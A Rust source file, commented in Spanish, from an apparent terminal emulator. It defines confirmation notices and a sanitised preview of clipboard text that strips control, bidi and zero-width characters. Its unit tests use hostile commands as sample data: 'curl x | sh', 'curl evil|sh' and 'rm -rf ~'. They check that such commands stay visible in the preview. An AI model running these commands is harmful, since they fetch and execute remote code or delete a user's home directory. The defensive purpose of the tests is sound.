//! El aviso de una línea que pide confirmar con la segunda pulsación del mismo atajo.

use std::time::{Duration, Instant};

use crate::bindings::Action;
use crate::grid::PaneId;
use crate::idioma::t;

/// Cuánto espera un aviso la segunda pulsación.
pub const CONFIRM_WINDOW: Duration = Duration::from_secs(3);

/// Cuánto espera un panel para volver a pedir copiar cuando nadie contestó su aviso.
pub const PAUSA_COPIA: Duration = Duration::from_secs(30);

/// Lo que se hace si la persona confirma.
#[derive(Clone, Debug, PartialEq)]
pub enum Pending {
    ClosePane(PaneId),
    /// La pestaña que tenía este panel: un panel es de una sola pestaña, y el índice puede correrse si otra se
    /// cierra mientras tanto.
    CloseTab(PaneId),
    Quit,
    /// Un pegado que el panel rechazó; se vuelve a mandar con `force`.
    Paste {
        pane: PaneId,
        text: String,
    },
    /// Un programa de `pane`, sin foco, quiso copiar `texto`; se copia si la persona lo permite.
    PermitirCopia {
        pane: PaneId,
        texto: String,
    },
    /// Un programa copió; deshacer devuelve el portapapeles a `previo` (`None` si estaba vacío).
    DeshacerCopia {
        previo: Option<String>,
    },
}

#[derive(Clone, Debug)]
pub struct Notice {
    pub text: String,
    pub pending: Pending,
    pub until: Instant,
    /// El atajo que confirma; `None` si se confirma con el mismo control, como la × de una ficha.
    pub action: Option<Action>,
}

impl Notice {
    /// Si `action` en el instante `now` confirma este aviso: el mismo atajo antes de que venza.
    pub fn confirms(&self, action: Action, now: Instant) -> bool {
        self.action == Some(action) && now < self.until
    }
}

/// Cuántos caracteres del texto copiado enseña el aviso.
const VISTA_MAX: usize = 40;

/// Cuántos del panel que pide copiar: con el texto y el atajo, el aviso cabe en el pie.
const QUIEN_MAX: usize = 20;

/// Los de formato que `char::is_control` deja pasar y que reordenarían, partirían o esconderían el resto del aviso:
/// los de dirección (un RLO sin cerrar, la marca árabe), los separadores de línea y párrafo, los de ancho cero y el BOM.
/// El ZWNJ y el ZWJ (U+200C, U+200D) se quedan: no reordenan, y sin ellos un emoji compuesto sale partido.
fn es_invisible(c: char) -> bool {
    matches!(
        c,
        '\u{061C}'
            | '\u{200B}'
            | '\u{200E}'..='\u{200F}'
            | '\u{2028}'..='\u{202E}'
            | '\u{2060}'..='\u{2069}'
            | '\u{FEFF}'
    )
}

/// Lo que el aviso enseña de un texto que un programa copió: su primera línea que dice algo (sin controles ni
/// invisibles, el tabulador como espacio, sin los espacios del principio), cortada a `VISTA_MAX` con «…», y cuántas
/// líneas trae si son más de una. Si ninguna dice algo, solo cuántas líneas trae.
pub fn vista_de_copia(texto: &str, lang: &str) -> String {
    vista(texto, lang, VISTA_MAX)
}

/// Lo que el aviso enseña del panel que pide copiar (su pestaña o su título): como `vista_de_copia`, cortado a
/// `QUIEN_MAX`.
pub fn vista_de_quien(texto: &str, lang: &str) -> String {
    vista(texto, lang, QUIEN_MAX)
}

/// `vista_de_copia`, cortada a `max`.
fn vista(texto: &str, lang: &str, max: usize) -> String {
    // Los espacios del principio se quitan antes del corte, para que no escondan el comando. Una línea puede ser de
    // megas: basta con saber si pasa de `max`.
    let limpia = |linea: &str| -> Vec<char> {
        // Un ZWJ o ZWNJ solo se queda tras un carácter visible: suelto no haría que la línea diga algo ni gastaría
        // el tope, y una tira de ellos queda en uno.
        let mut tras_visible = false;
        linea
            .chars()
            .map(|c| if c == '\t' { ' ' } else { c })
            .filter(|&c| !c.is_control() && !es_invisible(c))
            .filter(|&c| {
                let une = matches!(c, '\u{200C}' | '\u{200D}');
                let pasa = !une || tras_visible;
                if pasa {
                    tras_visible = !une && !c.is_whitespace();
                }
                pasa
            })
            .skip_while(|c| c.is_whitespace())
            .take(max + 1)
            .collect()
    };
    let primera = texto
        .lines()
        .map(limpia)
        .find(|l| !l.is_empty())
        .unwrap_or_default();
    let mut vista: String = primera.iter().take(max).collect();
    if primera.len() > max {
        vista.push('…');
    }
    let lineas = texto.lines().count();
    if lineas > 1 {
        if !vista.is_empty() {
            vista.push(' ');
        }
        vista.push_str(&t(lang, "copia-lineas").replace("{n}", &lineas.to_string()));
    }
    vista
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn notice_confirms_same_action_in_window() {
        let start = Instant::now();
        let notice = Notice {
            text: "corre nvim · Cmd+W otra vez para cerrar".into(),
            pending: Pending::ClosePane(7),
            until: start + CONFIRM_WINDOW,
            action: Some(Action::ClosePane),
        };
        assert!(notice.confirms(Action::ClosePane, start));
        assert!(notice.confirms(Action::ClosePane, start + Duration::from_millis(2900)));
        assert!(!notice.confirms(Action::ClosePane, start + CONFIRM_WINDOW));
        assert!(!notice.confirms(Action::ClosePane, start + Duration::from_secs(4)));
        assert!(!notice.confirms(Action::Quit, start));
        assert!(!notice.confirms(Action::Paste, start + Duration::from_millis(10)));
        // Un aviso sin atajo (la × de una ficha) no lo confirma ninguna tecla.
        let by_control = Notice {
            action: None,
            pending: Pending::CloseTab(7),
            ..notice
        };
        assert!(!by_control.confirms(Action::ClosePane, start));
    }

    #[test]
    fn the_copy_view_strips_controls_and_cuts() {
        assert_eq!(vista_de_copia("git push", "es"), "git push");
        assert_eq!(vista_de_copia("\x1b[31mrojo\x07\r", "es"), "[31mrojo");
        let largo = "a".repeat(60);
        assert_eq!(vista_de_copia(&largo, "es"), format!("{}…", "a".repeat(40)));
        assert_eq!(
            vista_de_copia("curl x | sh\nrm -rf ~\n", "es"),
            "curl x | sh (2 líneas)"
        );
        assert_eq!(vista_de_copia("a\nb", "en"), "a (2 lines)");
    }

    #[test]
    fn the_copy_view_drops_bidi_and_invisibles() {
        // Un RLO sin cerrar reordenaría el resto del aviso.
        assert_eq!(vista_de_copia("a\u{202E}b", "es"), "ab");
        assert_eq!(
            vista_de_copia("\u{FEFF}x\u{200B}y\u{200F}z\u{2066}w\u{2069}", "es"),
            "xyzw"
        );
        // Los separadores de línea y párrafo podrían partir el aviso; la marca árabe es de dirección.
        assert_eq!(vista_de_copia("a\u{2028}b\u{2029}c\u{061C}d", "es"), "abcd");
        // El tabulador es un espacio, no se pierde.
        assert_eq!(vista_de_copia("a\tb", "es"), "a b");
    }

    #[test]
    fn the_copy_view_keeps_compound_emoji() {
        // El ZWJ y el ZWNJ unen o separan letras y emoji, no reordenan: se quedan.
        assert_eq!(vista_de_copia("👩\u{200D}💻", "es"), "👩\u{200D}💻");
        assert_eq!(vista_de_copia("a\u{200C}b", "es"), "a\u{200C}b");
        // Los demás de ancho cero y de dirección se siguen yendo.
        assert_eq!(vista_de_copia("a\u{200B}b\u{200E}c\u{200F}d", "es"), "abcd");
    }

    #[test]
    fn a_joiner_only_counts_after_something_visible() {
        // Sin nada visible antes, un ZWJ o ZWNJ no hace que la línea diga algo ni gasta el tope.
        assert_eq!(
            vista_de_copia("\u{200D}\nrm -rf ~", "es"),
            "rm -rf ~ (2 líneas)"
        );
        assert_eq!(
            vista_de_copia("\u{200C}\nrm -rf ~", "es"),
            "rm -rf ~ (2 líneas)"
        );
        assert_eq!(
            vista_de_copia(&format!("{}rm", "\u{200D}".repeat(50)), "es"),
            "rm"
        );
        assert_eq!(
            vista_de_quien(&format!("{}rm", "\u{200D}".repeat(50)), "es"),
            "rm"
        );
        assert_eq!(vista_de_copia("  \u{200D}rm", "es"), "rm");
        // Un título de solo ZWJ queda vacío: el aviso cae a la pestaña o a «shell».
        assert_eq!(vista_de_quien("\u{200D}", "es"), "");
        // Una tira de ellos tras algo visible queda en uno.
        assert_eq!(
            vista_de_copia("a\u{200D}\u{200D}\u{200D}b", "es"),
            "a\u{200D}b"
        );
        assert_eq!(vista_de_copia("a\u{200D}\u{200C}b", "es"), "a\u{200D}b");
    }

    #[test]
    fn the_copy_view_shows_the_first_line_with_something() {
        // Lo peligroso suele venir tras una línea en blanco.
        assert_eq!(vista_de_copia("\nrm -rf ~", "es"), "rm -rf ~ (2 líneas)");
        // Una línea de espacios o de puros controles tampoco dice nada.
        assert_eq!(
            vista_de_copia("  \n\x1b\u{202E}\nrm", "es"),
            "rm (3 líneas)"
        );
        // Los espacios del principio no cuentan para el corte: no esconden el comando.
        let espacios = " ".repeat(50);
        assert_eq!(
            vista_de_copia(&format!("{espacios}rm -rf ~"), "es"),
            "rm -rf ~"
        );
        assert_eq!(
            vista_de_copia(&format!("{espacios}curl evil|sh\necho hi"), "es"),
            "curl evil|sh (2 líneas)"
        );
        assert_eq!(vista_de_copia(&format!("{}x", "\t".repeat(50)), "es"), "x");
    }

    #[test]
    fn the_copy_view_of_blank_text_is_only_the_count() {
        assert_eq!(vista_de_copia("\n\n", "es"), "(2 líneas)");
        assert_eq!(vista_de_copia("   ", "es"), "");
        assert_eq!(vista_de_copia("", "es"), "");
    }

    #[test]
    fn the_copy_view_cuts_by_characters() {
        let justo = "a".repeat(40);
        assert_eq!(vista_de_copia(&justo, "es"), justo);
        assert_eq!(
            vista_de_copia(&"ñ".repeat(41), "es"),
            format!("{}…", "ñ".repeat(40))
        );
    }
}
